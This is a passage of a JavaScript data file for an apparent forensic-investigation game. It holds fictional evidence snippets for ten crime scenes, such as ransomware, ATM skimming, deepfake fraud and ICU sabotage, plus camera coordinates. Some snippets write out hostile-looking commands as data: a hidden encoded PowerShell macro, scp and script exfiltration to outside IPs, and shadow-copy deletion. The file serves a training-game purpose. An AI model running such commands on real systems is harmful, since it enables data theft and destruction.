// =========================================================================
// DIGIPLAY SHARED FORENSIC TELEMETRY, CAMERA ZONES & CASE AMBIENCE DATA
// Shared between digiplay/index.html and ops/index.html
// =========================================================================
(function (root) {
  'use strict';

  const ARTIFACT_TELEMETRY = {
    // Case 1: The Suspicious Office
    usb: {
      tag: 'USBSTOR // EXFAT',
      title: 'USB Mass Storage Mount & Copy Log',
      snippet: '2026-12-29 02:14:09 UTC  USBSTOR\\DISK&VEN_SANDISK&PROD_ULTRA\nSerial: 4C530001180412119203  Drive: E:\\\n> robocopy C:\\Corp\\Finance E:\\_exfil\\ /E /ZB -> 1.42 GB OK'
    },
    sticky: {
      tag: 'CREDENTIAL ARTIFACT',
      title: 'Handwritten Admin Credential Note',
      snippet: 'Host: DC01-FINANCE.corp.local\nUser: svc_backup_adm\nTempPass: W!nter2026#Vault99  (MFA bypass window: 02:00-03:00)'
    },
    phone: {
      tag: 'MOBILE // SQLITE SMS',
      title: 'Recovered Encrypted Chat Message',
      snippet: '[02:11:44] FROM: +44-7700-900412 (Burner)\nMSG: "Inside room now. Badge cloned. Dropping ZIP to external."'
    },
    invoice: {
      tag: 'VBA MACRO // OLE',
      title: 'Malicious Macro Stream (vbaProject.bin)',
      snippet: 'Sub AutoOpen()\n  Shell "powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA..."\nEnd Sub  | SHA256: 8f4a92c1...e07b'
    },
    hdd: {
      tag: 'SMART // NTFS MFT',
      title: 'External Drive Partition & Timestamps',
      snippet: 'Volume: \\Device\\HarddiskVolume4 (2TB NTFS)\n$STANDARD_INFORMATION Created: 02:15:02 UTC\nArchive: R&D_Blueprints_2026.7z (AES-256 Encrypted)'
    },
    router: {
      tag: 'NETFLOW // PCAP',
      title: 'Outbound Rogue Tunnel Session',
      snippet: 'SRC 10.14.2.88:51924 -> DST 185.220.101.5:443 [TLS/TOR]\nBytes_Out: 1,488,291,004  Duration: 412s  Alert: EXFIL_ANOMALY'
    },
    laptop: {
      tag: 'BASH // SSH AUDIT',
      title: 'Live Terminal Exfiltration Script',
      snippet: '$ ./exfil_source_v2.sh --target 185.220.101.5\n[+] Compressing /srv/corp_core_src -> 100% COMPLETE\n[!] Shredding ~/.bash_history ... interrupted'
    },
    cctv: {
      tag: 'H.264 // RTSP',
      title: 'NVR Camera Tamper & Frame Drop Log',
      snippet: 'CAM-04 [CORP OFFICE] 02:09:58 -> SIGNAL LOSS (RTSP 404)\n02:10:01 Replay loop injected from 10.14.2.99 (MAC: 00:1A:2B:9F:44:10)'
    },
    crumpled: {
      tag: 'DOC // OCR RECOVERY',
      title: 'Reconstructed Shredded Memo',
      snippet: 'CONFIDENTIAL WIRE AUTHORIZATION // REF #8821-B\nDest IBAN: CH93-0076-2011-6238-5295-7  Amt: $148,500'
    },
    coffee: {
      tag: 'PHYSICAL TIMELINE',
      title: 'Thermal & Liquid Residue Check',
      snippet: 'Surface Temp: 36.8°C (Room ambient: 21.0°C)\nEstimated spill window: < 25 mins prior to IR arrival'
    },

    // Case 2: Insider Theft — Hotel Suite
    laptop2: {
      tag: 'SCP // SFTP LOG',
      title: 'Source Code Offshore Transfer Session',
      snippet: 'scp -i ~/.ssh/hotel_exfil.key corp_repo.tar.gz root@91.132.147.22:/drop/\ncorp_repo.tar.gz              100%  842MB  41.2MB/s  00:20'
    },
    burnerphone: {
      tag: 'SIGNAL // IMSI',
      title: 'Unregistered Prepaid Handset Log',
      snippet: 'IMEI: 358912094412081  SIM: Unregistered MVNO\n[01:48] Missed Call: UNKNOWN  [01:51] Msg: "Check room safe, wipe laptop"'
    },
    sdcard2: {
      tag: 'FAT32 // DCIM',
      title: 'MicroSD Sector Carving Summary',
      snippet: 'Capacity: 64GB MicroSDXC | Deleted entries: 19\nCarved: badge_rfid_dump.bin (0x00400) | floorplan_srv.pdf'
    },
    envelope: {
      tag: 'CURRENCY SERIALS',
      title: 'Unmarked Cash Batch Verification',
      snippet: 'Count: 150 x $100 USD ($15,000)\nATM Vault Batch Trace: Downtown Branch Kiosk #04 (23:40 UTC)'
    },
    badge2: {
      tag: 'PROXMARK // RFID',
      title: 'Cloned MIFARE Classic 1K Badge',
      snippet: 'UID: 4E:A2:99:1C  Facility Code: 204  Card ID: 00918 (Ops Dir)\nWrite Count: 1 (Cloned 01:12 UTC via Proxmark3)'
    },
    hdd2: {
      tag: 'BITLOCKER // IMG',
      title: 'Suitcase Drive Mount & Partition Table',
      snippet: 'GPT Partition 1: 2.0 TB [BitLocker-To-Go]  Salt: 9b21e4a0...\nLast mounted: DESKTOP-EXFIL02 @ 01:55:19 UTC'
    },
    stickyhotel: {
      tag: 'IOC // C2 LIST',
      title: 'Staging Server IP & Port Notes',
      snippet: 'C2-Primary: 91.132.147.22:8443\nDrop-SFTP:  194.26.135.80 (user: phantom_ops)'
    },
    shredded: {
      tag: 'OCR // ITINERARY',
      title: 'Recovered Flight & Courier Strip',
      snippet: 'FLIGHT TK-1942 -> ISTANBUL | DEP 05:45 AM\nCOURIER HANDOFF: GATE B12 / LOCKER 44'
    },
    vpnrouter: {
      tag: 'WIREGUARD // TUN0',
      title: 'Travel Router Tunnel Telemetry',
      snippet: 'Interface: wg0 (Endpoint 194.26.135.80:51820)\nHandshake: 2 mins ago | RX 48 MB / TX 912 MB (DNS Leaks blocked)'
    },
    notebook2: {
      tag: 'ESDA // INDENTATION',
      title: 'Spiral Pad Forensic Indentation Scan',
      snippet: 'Recovered page imprint: "NAS root pw -> R0om412!Temp\nBackup path: /mnt/vault/q4_mergers -> target ZIP"'
    },

    // Case 3: Ransomware Incident — SOC Server Room
    switch: {
      tag: 'SPAN // ARP LOG',
      title: 'Core Rack-2 Switch Port Telemetry',
      snippet: 'Gi1/0/14: LINK UP 1Gbps | MAC: de:ad:be:ef:13:37 (UNKNOWN)\nACL Violation: Lateral SMB (445/TCP) sweep across 10.20.0.0/24'
    },
    nas: {
      tag: 'SMB // VSS WIPE',
      title: 'NAS Shadow Copy Deletion Audit',
      snippet: '[03:04:11] vssadmin.exe delete shadows /all /quiet (RC=0)\n[03:04:19] 14,820 files renamed -> *.lockbit3 on \\\\NAS01\\Prod'
    },
    fw: {
      tag: 'NGFW // IDS ALERT',
      title: 'Firewall Outbound C2 Beacon Burst',
      snippet: 'ALERT CRIT: 10,412 blocked/flagged flows -> 185.141.27.99:443\nSignature: ET MALWARE LockBit 3.0 Exfil Beacon (14.2 GB queued)'
    },
    redusb: {
      tag: 'HID // BADUSB',
      title: 'Rogue Red USB Descriptor & Payload',
      snippet: 'VID: 1B4F PID: 9206 (Keyboard HID + Mass Storage Composite)\nAutorun payload: \\stage\\encryptor_x64.exe (Signed: INVALID)'
    },
    crypto: {
      tag: 'BIP-39 // LEDGER',
      title: 'Hardware Wallet Address Telemetry',
      snippet: 'BTC SegWit: bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh\nPending Escrow: 4.50 BTC (~$412,000 USD)  Tx: unconfirmed'
    },
    phish: {
      tag: 'SPF/DKIM FAIL',
      title: 'Quarantined Spear-Phishing Printout',
      snippet: 'From: "IT Security" <sec-update@corp-supp0rt.xyz>\nReturn-Path: bounce@198.51.100.77  SPF: FAIL  DKIM: NONE'
    },
    lockedpc: {
      tag: 'VOLATILITY // RAM',
      title: 'Live Ransomware Process & Mutex',
      snippet: 'PID 3108  lb3_locker.exe  Parent: cmd.exe (PID 1940)\nMutex: Global\\LB3_9921A_LOCK  Encryption Threads: 16 active'
    },
    btc: {
      tag: 'RANSOM NOTE',
      title: 'Restore-My-Files.txt Hash & Wallet',
      snippet: '~~~ LOCKBIT 3.0 ~~~  Personal ID: LB-8849-CORP\nTOR Portal: http://lockbit7z2j...onion | Deadline: 47h 59m'
    },
    malware: {
      tag: 'LEGACY // MBR',
      title: 'Legacy Floppy Dropper Image',
      snippet: 'FS: FAT12  Sector 0 Bootkit + \\TOOLS\\SAM_DUMP.COM\nStrings: "lsass.exe", "SeDebugPrivilege", "mimikatz_x86"'
    },
    backup: {
      tag: 'IMMUTABLE SSD',
      title: 'Offline Air-Gapped Backup Check',
      snippet: 'Snapshot ID: SNAP-20261228-2359  Status: INTACT (Read-Only)\nIntegrity SHA-256 verified against cold manifest -> CLEAN'
    },

    // Case 4: ATM Skimming Workshop
    skimmer: {
      tag: 'HARDWARE // SKIMMER',
      title: 'ATM Card-Slot Shroud Read Head',
      snippet: 'MagHead: Dual-Track F2F Decoder -> Atmel ATtiny85\nStored Dumps: 312 Track1/Track2 records in 64KB EEPROM'
    },
    pinhole: {
      tag: 'SPYCAM // 1080P',
      title: 'Concealed PIN Keypad Lens Telemetry',
      snippet: 'Sensor: OV2640 Micro-CMOS  Storage: 32GB Internal NAND\nLast clip: REC_0419.mp4 (01:14 duration, keypad angle locked)'
    },
    msr: {
      tag: 'MSR605 // USB-TTL',
      title: 'Magnetic Stripe Encoder Buffer',
      snippet: 'Port: /dev/ttyUSB0 @ 9600bps  Mode: HiCo 2750 Oe Write\nLast Write: ;4532018944102291=2804201000000001?'
    },
    blankcards: {
      tag: 'EMV // JCOP',
      title: 'Blank PVC Smartcard Batch Log',
      snippet: 'ATR: 3B F8 13 00 00 81 31 FE 45 4A 43 4F 50 76 32 34 31\nChip: JCOP21-36K Unfused (Ready for APDU Track2 personalization)'
    },
    jtag: {
      tag: 'SWD // JTAG',
      title: 'Firmware Extraction Probe Log',
      snippet: 'Target: STM32F407VG (ATM Dispenser MCU) @ 4.0 MHz SWD\nDumped 512KB Flash -> ./atm_cash_dispense_v4.bin'
    },
    solderpcb: {
      tag: 'SPI FLASH // PCB',
      title: 'Modified ATM Card Reader Logic Board',
      snippet: 'Rework: 30AWG Kynar jumper U4-Pin7 -> ESP32-C3 UART TX\nExfil mode: Passive sniff of ISO-7816 ATR + Track2 bytes'
    },
    gsmmodule: {
      tag: 'SIM800L // GSM',
      title: 'Cellular SMS Dump Exfiltration Log',
      snippet: 'AT+CMGS="+380631994021"\n> "BATCH#14: 48 Track2+PIN pairs uploaded -> drop_panel_09"'
    },
    receipt: {
      tag: 'THERMAL // POS',
      title: 'Test Diagnostic Slip Printout',
      snippet: 'TERMINAL ID: ATM-0492-NORTH | TEST DISPENSE: $20.00\nERR: SHROUD_SENSOR_BYPASS  RESP: 00 APPROVED (DEV KEY)'
    },
    raspi: {
      tag: 'LINUX // CRON',
      title: 'Rogue Jackpotting Pi Telemetry',
      snippet: 'Host: raspberrypi-atm  OS: Kali ARM64\ncron: @reboot python3 /opt/jackpot/xfs_dispense.py --loop'
    },
    schematic: {
      tag: 'CAD // WIRING',
      title: 'ATM Fascia Tamper Loop Diagram',
      snippet: 'PIN_12 (GREEN): Door Reed Switch -> Bypass via 4.7kOhm resistor\nPIN_04 (RED): +12V Aux Tap -> Skimmer & Camera Rail'
    },

    // Case 5: Rogue Drone & RF Intercept
    drone: {
      tag: 'UAV // TELEMETRY',
      title: 'Quadcopter Flight Controller Blackbox',
      snippet: 'Home GPS: 12.9716 N, 77.5946 E (Adjacent Corp Rooftop)\nMax Alt: 142m  Payload Drop Triggered @ 02:31:18 UTC'
    },
    flightctrl: {
      tag: 'ARDUPILOT // BIN',
      title: 'Flight Controller MicroSD Waypoints',
      snippet: 'WP1: Launch  WP2: Hover Window-14F (Wi-Fi Sniff 180s)\nWP3: Emergency Motor Cutout -> Crash impact 6.4G'
    },
    pineapple: {
      tag: '802.11 // KARMA',
      title: 'Rogue Wi-Fi Evil Twin Capture Log',
      snippet: 'Spoofed SSID: "CORP_EXEC_5G"  Channel: 36 (5180 MHz)\nCaptured Handshakes: 7 EAPOL PMKID hashes (corp_vpn_user)'
    },
    yagi: {
      tag: 'RF // 2.4-5.8GHZ',
      title: 'Directional Yagi Gain Alignment',
      snippet: 'Center Freq: 5.745 GHz  Gain: 14 dBi  Beamwidth: 32 deg\nAzimuth locked on Target Building Floor 14 Executive Wing'
    },
    fieldtablet: {
      tag: 'SDR // WATERFALL',
      title: 'Spectrum Analyzer Sweep Capture',
      snippet: 'Peak RSSI: -34 dBm @ 2.437 GHz (Deauth flood burst)\nBandwidth: 20 MHz  SNR: +28 dB  Protocol: 802.11ac'
    },
    lipopack: {
      tag: 'BMS // POWER LOG',
      title: '6S LiPo Smart Battery Cycle Dump',
      snippet: 'Pack: 22.2V 6000mAh  Cycles: 14  Charge Time: 01:10 UTC\nRemaining: 38% (Disconnected suddenly on rooftop impact)'
    },
    gimbal: {
      tag: 'MP4 // EXIF GPS',
      title: 'Detached 3-Axis Gimbal Camera',
      snippet: 'File: DJI_0048.MP4 (4K 60fps)  Lens: 24mm f/2.8\nFrame 1420: Clear capture of badge access keypad inside room'
    },
    rfmap: {
      tag: 'RECON // FREQ PLAN',
      title: 'Target Building RF Survey Sheet',
      snippet: 'Corp Guest VLAN: Ch 6 (Open) | Exec WPA2-Ent: Ch 36/149\nSecurity Guard UHF: 462.6125 MHz (CTCSS 110.9 Hz)'
    },
    faraday: {
      tag: 'RF SHIELD // 90DB',
      title: 'Faraday Bag Attenuator Check',
      snippet: 'Isolation: -92 dB (700 MHz - 6 GHz)\nContents: 2 x Cloned Keyfobs + Encrypted microSD Card'
    },
    tampertag: {
      tag: 'PHYSICAL // SEAL',
      title: 'Snapped Rooftop Access Latch Seal',
      snippet: 'Seal ID: SEC-ROOF-4419 (Cut edge angle: 45 deg wire cutter)\nMatch against toolkit flush-cutters recovered on scene'
    },

    // Case 6: Deepfake Extortion Studio
    deepfakepc: {
      tag: 'PYTORCH // CUDA',
      title: 'Real-Time Face-Swap Pipeline Log',
      snippet: 'Model: DeepFaceLive_HQ256_RTX4090 (FPS: 58.4 | Loss: 0.011)\nSource Face: CFO_Keynote_Dataset (14,200 aligned frames)'
    },
    voiceclone: {
      tag: 'TTS // VOICE MODEL',
      title: 'Zero-Shot Voice Cloning Inference',
      snippet: 'Checkpoint: cfo_voice_v3_48kHz.pth  Latency: 140ms\nPhrase Gen: "Approve urgent $2.4M acquisition wire immediately."'
    },
    voipbox: {
      tag: 'SIP // RTP SPOOF',
      title: 'SIP Caller-ID Spoofing Gateway',
      snippet: 'INVITE sip:treasury@corp.com SIP/2.0\nFrom: "CFO Mobile" <sip:+12125550199@spoof.trunk.io>'
    },
    virtualcam: {
      tag: 'OBS // V4L2LOOP',
      title: 'Virtual Camera Capture Injection',
      snippet: 'Device: /dev/video4 (Spoofed Logitech C920 HD Pro)\nOutput routed into Zoom Corporate Treasury Bridge #991-204'
    },
    nvmedrive: {
      tag: 'NVME // EXT4',
      title: 'Scraped Executive Biometric Dataset',
      snippet: '/mnt/nvme0n1/datasets/exec_video_corpus (1.8 TB)\nContents: 42 YouTube keynotes + 310 lossless WAV voice clips'
    },
    gpupack: {
      tag: 'NVIDIA-SMI // LOG',
      title: 'Dual-GPU Training Rig Utilization',
      snippet: 'GPU 0: RTX 4090 24GB (98% Util | 74°C)\nGPU 1: RTX 4090 24GB (97% Util | 72°C) — Training epoch 48000'
    },
    audioiface: {
      tag: 'ASIO // 48KHZ',
      title: 'XLR Studio Routing & Pitch Shift',
      snippet: 'Input 1: Shure SM7B -> Realtime Neural Voice Filter\nOutput: Virtual Aux Bus -> VoIP SIP Trunk'
    },
    scriptnotes: {
      tag: 'SOCIAL ENG SCRIPT',
      title: 'CFO Impersonation Call Cue Sheet',
      snippet: 'Step 1: Mention board NDA urgency  Step 2: Bypass dual-signoff\nFallback: Blame airport Wi-Fi if video lip-sync lags'
    },
    burnerwifi: {
      tag: '5G CPE // IMEI',
      title: 'Untraceable 5G Studio Router',
      snippet: 'WAN: Anonymous eSIM 5GSA | Local LAN: 192.168.88.0/24\nMAC Randomization: ENABLED | VPN Killswitch: ACTIVE'
    },
    webcamrig: {
      tag: 'OPTICS // CHROMA',
      title: 'Studio Calibration & Green Screen Sync',
      snippet: 'Keying Color: #00B140 (Spill suppress: 82%)\nSoftbox Temp: 5600K matched to target office background'
    },

    // Case 7: Supply Chain Implant — Port Container Bay
    craneplc: {
      tag: 'MODBUS // S7-1500',
      title: 'Gantry Crane PLC Register Tamper',
      snippet: 'PLC: Siemens S7-1500  Slot 2  Reg 40108: OVERLOAD_INTERLOCK=0\nUnauthorized Write from IP 10.77.4.201 @ 01:42:08 UTC'
    },
    containerseal: {
      tag: 'ISO-17712 // BOLT',
      title: 'Cut High-Security Container Seal',
      snippet: 'Manifest Seal: MSCU-8841209  Status: SEVERED & GLUED\nReplaced with counterfeit bolt #MSCU-8841209-B'
    },
    rfidgate: {
      tag: 'UHF // EPC GEN2',
      title: 'Tampered Port Gate RFID Reader',
      snippet: 'Tag Read: CONT-MSCU992140  Status: BYPASS_CUSTOMS_HOLD\nInjected via inline RS-485 repeater behind reader housing'
    },
    maritimesat: {
      tag: 'INMARSAT // L-BAND',
      title: 'Maritime Satcom C2 Uplink Log',
      snippet: 'Terminal: FleetBroadband-500  Beam: IOR-04\nEncrypted Burst TX: 128 KB -> 45.142.120.11:9001 (02:05 UTC)'
    },
    manifesttab: {
      tag: 'EDI // CUSCAR',
      title: 'Altered Container Manifest Tablet',
      snippet: 'Container: MSCU-992140-7  Orig Weight: 24,800 kg (Auto Parts)\nModified Bay Row: B-04 -> Cleared Exit Lane 2 without X-ray'
    },
    aisspoofer: {
      tag: 'NMEA 0183 // AIS',
      title: 'AIS Vessel Transponder Spoofer',
      snippet: '!AIVDM,1,1,,A,15M67FC000G?ufbE`FepT@3n00Sa,0*5C\nSpoofed MMSI: 366999112 -> Reported vessel 4.2 NM offshore'
    },
    bmccard: {
      tag: 'IPMI // SPI FLASH',
      title: 'Implanted Server BMC Chip',
      snippet: 'SPI Chip: MX25L25645G  Modified Bootblock @ 0x000000\nHidden Implant: /lib/systemd/bmc-beacon (Root backdoor)'
    },
    spiflasher: {
      tag: 'CH341A // EEPROM',
      title: 'SOIC-8 Clip Flash Programmer',
      snippet: 'Chip Detect: Winbond 25Q256JV  Verify: 100% MATCH\nFlashed image: crane_plc_backdoor_v2.bin (32 MB)'
    },
    customsstamp: {
      tag: 'FORGERY // CUSTOMS',
      title: 'Counterfeit Clearance Stamp Pad',
      snippet: 'Engraved Die: "PORT AUTHORITY CLEARED - BAY 07"\nInk UV check: Lacks official micro-fluorescence tracer'
    },
    iridium: {
      tag: 'SBD // SATELLITE',
      title: 'Iridium Satellite Burst Handset',
      snippet: 'IMEI: 300434060192840  Last SBD Msg Sent: 02:19:44 UTC\nPayload: "Gate B2 clear. Cargo container on truck #44."'
    },

    // Case 8: Smart Vault Heist — Bank Safety-Deposit Room
    safescope: {
      tag: 'ACOUSTIC // 48KHZ',
      title: 'Piezo Tumbler Listening Amplifier',
      snippet: 'Peak Resonant Clicks: Wheel-1 (42), Wheel-2 (19), Wheel-3 (77)\nSNR Gain: +36 dB bandpass 800Hz-4.2kHz'
    },
    thermalpad: {
      tag: 'FLIR // 640X480',
      title: 'Thermal Keypad Residual Imprint',
      snippet: 'Hotspot Decay Order: [8] 33.4°C -> [3] 32.1°C -> [1] 31.0°C -> [6] 29.8°C\nDerived PIN Sequence: 8-3-1-6'
    },
    biomold: {
      tag: 'SILICONE // UV 365NM',
      title: 'Latent Fingerprint Silicone Spoof',
      snippet: 'Template: Vault Manager Left Thumb (Lifted from glass door)\nConductivity: Saline-doped gelatin layer (Fools capacitive sensor)'
    },
    laserbypass: {
      tag: 'OPTICS // 650NM',
      title: 'Beam-Splitter Optical Relay Prism',
      snippet: 'Beam Continuity: MAINTAINED (Receiver sees 99.2% intensity)\nRedirected path around Vault Corridor Sensor Array #2'
    },
    vaulttablet: {
      tag: 'MODBUS // TIMELOCK',
      title: 'Bank Vault PLC Override Tablet',
      snippet: 'Session: ADMIN_OVERRIDE -> Coil 0x0012 (TIME_LOCK_HOLD) = FALSE\nForced unlock timestamp: 02:44:02 UTC (Outside bank hours)'
    },
    borescope: {
      tag: 'OPTIC // 5.5MM',
      title: 'Borescope Lock-Pin Inspection Cam',
      snippet: 'Rec Snapshot: BOX_088B_PIN_TUMBLER.JPG\nLight: 6 x Micro-LED @ 100% | Depth: 11.4 cm inside keyway'
    },
    masterkey: {
      tag: 'CNC // KEY MILLING',
      title: 'Freshly Milled Brass Guard Key',
      snippet: 'Bitting Profile: 4-2-6-1-5-3 (Matches Custody Box #88-B)\nMicroscopy: Fresh brass burrs -> cut < 4 hours ago'
    },
    motionjam: {
      tag: 'ULTRASONIC // 40KHZ',
      title: 'Volumetric Motion Sensor Blinder',
      snippet: 'Carrier: 40.0 kHz Continuous Wave (118 dB SPL)\nResult: Masked Doppler return inside 6m vault corridor'
    },
    alarmbox: {
      tag: 'REED LOOP // TAMPER',
      title: 'Spliced Vault Door Contact Jumper',
      snippet: 'Zone 01 (Vault Door Magnetic Contact): Shunted via 2.2k EOL\nPanel status spoofed as "CLOSED & SECURE" during breach'
    },
    vaultledger: {
      tag: 'AUDIT // FORGERY',
      title: 'Doctored Custodian Access Register',
      snippet: 'Entry #409: Box #88-B  Time: 02:40  Auth: M.Vance (FORGED)\nCross-check: Badge M.Vance swiped 0 km away? NO — at home.'
    },

    // Case 9: Hospital ICU Sabotage
    infusion: {
      tag: 'IOMT // FIRMWARE',
      title: 'Compromised IV Pump Dose Override',
      snippet: 'Model: MediFlow-X9  FW: 4.2.1-MODIFIED (Checksum FAIL)\nACTIVE RATE: 999 mL/hr (Ordered limit: 15 mL/hr!)  [CRIT ALARM]'
    },
    vitalsmon: {
      tag: 'HL7 // SPOOFED ECG',
      title: 'Wall ICU Telemetry Replay Screen',
      snippet: 'Stream Source: 172.16.88.42 (MITM Bridge) != Bedside Module\nDisplay: Static 72 BPM loop replayed over actual bradycardia!'
    },
    hl7box: {
      tag: 'MLLP // TCP:2575',
      title: 'Rogue HL7 Clinical Gateway Bridge',
      snippet: 'MSH|^~\\&|FAKE_ICU|BED04||NURSE_STA||ORU^R01|9912|P|2.5\nPID|||PT-44102||DOE^JANE  -> Injecting fabricated normal vitals'
    },
    dicompc: {
      tag: 'DICOM // C-MOVE',
      title: 'Radiology PACS Exfiltration Alert',
      snippet: 'C-MOVE Request: 412 CT/MRI Studies -> AE_TITLE: EXFIL_NODE\nDest IP: 193.142.30.18:11112 (Unencrypted DICOM stream)'
    },
    walltap: {
      tag: 'ETH TAP // MITM',
      title: 'Inline Headwall Network Tap',
      snippet: 'Link: 100BASE-TX Inline Tap between Wall Jack & Bedside Monitor\nPacket Drop Rule: Suppresses Nurse-Call UDP alert port 5004'
    },
    blehub: {
      tag: 'BLE 5.2 // ZIGBEE',
      title: 'Wearable Patient Sensor Jammer',
      snippet: 'BLE Adv Flood on Ch 37/38/39 | Zigbee Ch 15 Jamming Pulse\nDisconnected 4 wireless pulse-oximetry patches in ICU Ward B'
    },
    rs232dongle: {
      tag: 'DB-9 // SERIAL',
      title: 'Pump Maintenance Key Dump Cable',
      snippet: 'UART 115200 8N1 > dump_eeprom 0x0000 0x1000\nExtracted: WIFI_PSK="HospMedNet!2026" | ADMIN_PIN="9482"'
    },
    usprobe: {
      tag: 'USB-C // ROGUE AP',
      title: 'Modified Portable Ultrasound Probe',
      snippet: 'Added internal ESP8266 bridge inside probe grip\nBridges Hospital Clinical LAN <-> External Attacker Laptop'
    },
    rfidband: {
      tag: 'HF RFID // 13.56MHZ',
      title: 'Forged Patient Wristband Encoder',
      snippet: 'Encoded Tag ID: PT-44102 -> Swapped medication barcode\nMismatch detected vs Pharmacy EHR Master Record'
    },
    biomedlog: {
      tag: 'CLINICAL ENG LOG',
      title: 'Biomed Maintenance Override Binder',
      snippet: 'Default Factory Service Code: 9482-ADMIN (Unchanged)\nNote: "Patch Wi-Fi firmware on Bed 4 pumps postponed"'
    },

    // Case 10: Airport ATC Tower Sabotage
    radarscope: {
      tag: 'ASTERIX // CAT-048',
      title: 'Primary Approach Radar Ghost Injection',
      snippet: 'Tracks Active: 18 (14 Uncorrelated 1090ES Ghost Targets)\nTarget GHOST-09: Alt 1,200ft  Hdg 270  Final Approach RWY 27R'
    },
    adsbspoofer: {
      tag: '1090ES // FPGA',
      title: 'Dual-Antenna ADS-B Spoofer Rig',
      snippet: 'TX Power: +24 dBm @ 1090.0 MHz  Frame Rate: 40 msg/sec\nInjected Squawk 7700 Emergency + False Runway Incursion ICAO'
    },
    flightbox: {
      tag: 'ARINC-717 // FDR',
      title: 'Cockpit Voice & Flight Data Analyzer',
      snippet: 'Param Sync: GPS Pos vs Ground Radar Diverge by 2.4 NM\nTCAS RA Triggered on Flight JB-402 due to phantom squawk'
    },
    modesunit: {
      tag: 'MODE-S // 1030MHZ',
      title: 'Interrogator & Transponder Test Log',
      snippet: 'Last TX Burst: ICAO 4CA88F (Spoofed Callsign: GHOST77)\nDF17 Extended Squitter Position Replay Buffer: ACTIVE'
    },
    vhfconsole: {
      tag: 'VHF // 118.400MHZ',
      title: 'Airband Tower Radio Carrier Log',
      snippet: 'Freq: 118.400 MHz (Tower Primary)  AM Squelch: OVERRIDDEN\nInterference: Unmodulated dead-carrier blocking pilot readbacks'
    },
    arincbus: {
      tag: 'ARINC-429 // AVIONICS',
      title: 'Avionics Calibration Bus Tap',
      snippet: 'Label 310 (Present Pos Lat) & Label 311 (Lon) Modified\nInjected -0.045 deg offset into GLS approach reference'
    },
    flightstrips: {
      tag: 'ATC STRIP // HANDOFF',
      title: 'Tampered Paper Flight Progress Strips',
      snippet: 'Strip #JB-402: Cleared RWY 27R -> Manually altered to 09L\nContradicts ATIS Wind 270@18kt (Creates head-on conflict)'
    },
    metarscreen: {
      tag: 'ATIS // METAR SPOOF',
      title: 'Altered ATIS Weather & Runway Display',
      snippet: 'BROADCAST OVERRIDE: "RWY 27R CLOSED — DIVERT TO 09L"\nGenuine METAR: 27018G26KT 10SM FEW030 (27R operational)'
    },
    rfattenuator: {
      tag: 'GPS L1 // 1575.42MHZ',
      title: 'Coaxial Inline GPS Notch Filter',
      snippet: 'S21 Attenuation: -48 dB @ 1575.42 MHz (GPS L1 Band)\nInstalled inline on Tower Reference Timing Receiver Antenna'
    },
    towerpass: {
      tag: 'HID ICLASS // RAMP',
      title: 'Cloned Airfield Ramp Access Smartcard',
      snippet: 'Badge ID: ATC-RAMP-0792  Gate Log: Tower Stairwell 02:14\nCardholder "J.Miller" confirmed off-duty at time of swipe'
    }
  };

  const CASE_CAMERA_ZONES = {
    1: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'DESK', pos: [-0.25, 1.9, 2.35], target: [-0.2, 0.78, 0.0] },
      { label: 'PRINTER & BIN', pos: [-0.55, 1.95, 2.35], target: [-1.75, 0.65, 0.15] },
      { label: 'CABINET & CCTV', pos: [0.35, 2.25, 1.95], target: [2.05, 1.45, -1.55] }
    ],
    2: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'HOTEL DESK', pos: [-1.4, 1.9, 2.55], target: [-1.4, 0.76, 0.4] },
      { label: 'BED & SUITCASE', pos: [0.95, 2.15, 1.85], target: [0.55, 0.55, -0.95] }
    ],
    3: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'SOC DESK', pos: [-1.55, 1.95, 2.45], target: [-1.55, 0.82, 0.25] },
      { label: 'SERVER RACKS', pos: [0.0, 2.1, 1.45], target: [0.0, 0.85, -2.4] }
    ],
    4: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'WORKBENCH', pos: [0.0, 1.95, 2.35], target: [0.0, 0.8, 0.2] },
      { label: 'ATM & RACK', pos: [0.85, 2.15, 1.75], target: [1.3, 1.15, -2.0] }
    ],
    5: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'RF TABLE', pos: [0.15, 2.0, 2.3], target: [0.0, 0.8, 0.1] },
      { label: 'DRONE FLOOR', pos: [-0.7, 2.1, 2.55], target: [-0.85, 0.35, 0.45] },
      { label: 'CRATE & PARAPET', pos: [0.65, 2.2, 1.55], target: [0.95, 0.65, -1.4] }
    ],
    6: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'EDITING DESK', pos: [0.0, 1.95, 2.4], target: [0.0, 0.82, -0.1] },
      { label: 'CAM & RIG', pos: [-0.65, 2.05, 2.3], target: [-1.45, 0.72, 0.35] },
      { label: 'GPU & STUDIO', pos: [1.1, 2.05, 2.25], target: [1.35, 0.55, -0.15] }
    ],
    7: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'DOCK BENCH', pos: [0.0, 1.95, 2.35], target: [0.0, 0.82, 0.1] },
      { label: 'PORT & CRANES', pos: [-1.45, 2.45, 2.75], target: [-0.3, 1.05, -1.5] }
    ],
    8: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'VAULT TABLE', pos: [-0.1, 1.95, 2.35], target: [-0.1, 0.78, -0.05] },
      { label: 'LOCKSMITH CART', pos: [0.55, 2.0, 2.35], target: [1.55, 0.8, 0.15] },
      { label: 'VAULT & ALARM', pos: [-0.4, 2.3, 1.9], target: [-2.2, 1.25, -2.0] }
    ],
    9: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
      { label: 'CRASH CART', pos: [1.45, 2.0, 2.25], target: [1.45, 0.92, -0.15] },
      { label: 'ICU BED & WALL', pos: [-0.35, 2.25, 2.5], target: [-0.65, 1.15, -1.3] }
    ],
    10: [
      { label: 'OVERVIEW', pos: [0, 3.2, 5.2], target: [0, 0.8, 0] },
